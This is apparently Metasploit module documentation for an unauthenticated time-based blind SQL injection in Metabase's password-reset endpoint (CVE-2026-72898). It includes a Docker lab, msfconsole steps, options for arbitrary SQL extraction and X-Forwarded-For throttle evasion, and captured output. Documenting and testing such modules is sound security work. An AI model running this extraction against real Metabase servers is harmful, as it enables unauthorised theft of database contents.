## Vulnerable Application

Metabase is a business-intelligence application. CVE-2026-72898 lets an
unauthenticated client inject SQL into its application database through
`POST /api/session/reset_password`. This module uses PostgreSQL conditional
sleep queries to retrieve one scalar value. It requires a PostgreSQL application
database; it does not support the default H2 application database.

The [vendor security update](https://www.metabase.com/blog/security-update-6-aug-2026)
identifies these affected and fixed versions. The `x` is `0` for OSS and `1`
for Enterprise.

| Branch | Affected versions | First fixed version |
|--------|-------------------|---------------------|
| 58 | x.58.0 through x.58.23 | x.58.24 |
| 59 | x.59.0 through x.59.20 | x.59.21 |
| 60 | x.60.0 through x.60.16 | x.60.17 |
| 61 | x.61.0 through x.61.10 | x.61.11 |
| 62 | x.62.0 through x.62.8 | x.62.9 |
| 63 | x.63.0 through x.63.4 | x.63.5 |

The [pinned EQSTLab PoC](https://github.com/EQSTLab/CVE-2026-72898/tree/123392d97ffaf80e39a0d7c9aa0f5bb1601edc6d)
includes a Docker setup using the genuine `metabase/metabase:v0.62.1` image.
It installs a local PostgreSQL application database and completes initial setup.
It also configures `MB_SOURCE_ADDRESS_HEADER=X-Forwarded-For`; this allows the
module to change the client address used by Metabase's password-reset throttle.
That header must be trusted by the actual target configuration for this technique
to work.

```bash
git clone https://github.com/EQSTLab/CVE-2026-72898.git metabase-72898
cd metabase-72898
git checkout 123392d97ffaf80e39a0d7c9aa0f5bb1601edc6d
docker build --tag metabase-72898:vulnerable .
docker run --detach --name metabase-72898-vulnerable \
  --shm-size 256m --publish 127.0.0.1:3000:3000 metabase-72898:vulnerable
curl --fail --silent --show-error http://127.0.0.1:3000/api/health
```

Wait for `/api/health` to return `{"status":"ok"}` and for
`/api/session/properties` to report `"has-user-setup":true`. To create a patched
control with the same application-database and setup configuration:

```bash
sed 's#^FROM metabase/metabase:v0\.62\.1$#FROM metabase/metabase:v0.62.9#' Dockerfile |
  docker build --file - --tag metabase-72898:patched .
docker run --detach --name metabase-72898-patched \
  --shm-size 256m --publish 127.0.0.1:3001:3000 metabase-72898:patched
curl --fail --silent --show-error http://127.0.0.1:3001/api/health
```

For a remote lab, bind the published ports to that lab host's address and use
that address for `RHOSTS`.

## Verification Steps

1. Install and initialize the vulnerable application as above.
1. Start `msfconsole`.
1. Do: `use auxiliary/gather/metabase_password_reset_sqli`
1. Do: `set RHOSTS 127.0.0.1`
1. Do: `check`
1. The check should report `Vulnerable` after confirming repeated PostgreSQL
   conditional sleeps.
1. Do: `run verbose=true`
1. The default query should return `metabase` and save the result as loot.
1. Do: `set SQL SELECT current_user`
1. Do: `run`
1. The lab should return its PostgreSQL role, `mb`.
1. Do: `set RPORT 3001`
1. Do: `check`
1. The patched `0.62.9` control should be reported as `Safe`.

## Options

### SQL

The PostgreSQL query to execute. It must return at most one row and exactly one
column, and the value must remain stable throughout extraction. Each timing
probe executes the query again; there is no shared database snapshot. A value
that changes between probes can produce reconstructed bytes that no single
query execution returned.

The default is `SELECT current_database()`. The result is converted to UTF-8
bytes; SQL `NULL` becomes an empty string. Use an aggregate, deterministic
`ORDER BY` with `LIMIT 1`, or an appropriate `WHERE` clause for queries that
could return several rows. Blind extraction needs several HTTP requests per
result byte, so larger results take longer. The console shows an escaped,
quoted representation, including escapes for Framework color markup, while the
loot file contains the original bytes.

Framework writes a local loot file and also registers the recovered value with
the active data service and workspace, when configured. If a remote data
service is active, it receives the full result. The path printed by the module
identifies the local copy; it does not mean the result is stored only on that
machine. Select the intended data service and workspace before collection.

### MaxRequests

Advanced option limiting password-reset requests per timing check or extraction
attempt. The default is `4096`. Successful AutoCheck probes count toward the
following extraction's budget. Reaching the limit aborts the operation without
saving a partial query result. Reduce the result size or increase this value
when extracting larger values.

### SourceAddressHeader

Advanced option naming the client-address HTTP header Metabase trusts. The
default is `X-Forwarded-For`. Each SQL probe supplies a fresh address. Unset the
option to omit the header. The target must actually use this header, typically
through `MB_SOURCE_ADDRESS_HEADER`, and its reverse proxy must preserve the
supplied value. Both HTTP 429 and the older HTTP 400 throttle response stop
extraction with a throttling error.

### SqliDelay

Framework's delay in seconds for each true timing predicate. The default is
`1.0`. Increase it if ordinary network or application latency approaches that
value. Set `HttpClientTimeout` high enough to receive the delayed responses.

## Scenarios

### Metabase 0.62.1 on Alpine Linux 3.23.4 with PostgreSQL 18.7

The following console commands were executed against the Docker lab on
December 16, 2026:

```text
use auxiliary/gather/metabase_password_reset_sqli
set RHOSTS 10.5.134.138
set RPORT 3000
set VERBOSE true
check
run
exit -y
```

Complete captured console output:

```text
RHOSTS => 10.5.134.138
RPORT => 3000
VERBOSE => true
[+] 10.5.134.138:3000 - The target is vulnerable. Metabase 0.62.1 executed PostgreSQL conditional sleep probes
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Metabase 0.62.1 executed PostgreSQL conditional sleep probes
[*] Extracting the SQL query result
[*] {SQLi} Executing (SELECT convert_to(COALESCE((SELECT current_database())::text, ''), 'UTF8'))
[*] {SQLi} Time-based injection: expecting output of length 8
[+] Query result: "metabase"
[+] Query result saved to /tmp/msf-metabase-72898/loot/20261216164106_default_10.5.134.138_metabase.sqli.qu_153334.txt
[*] Auxiliary module execution completed
```
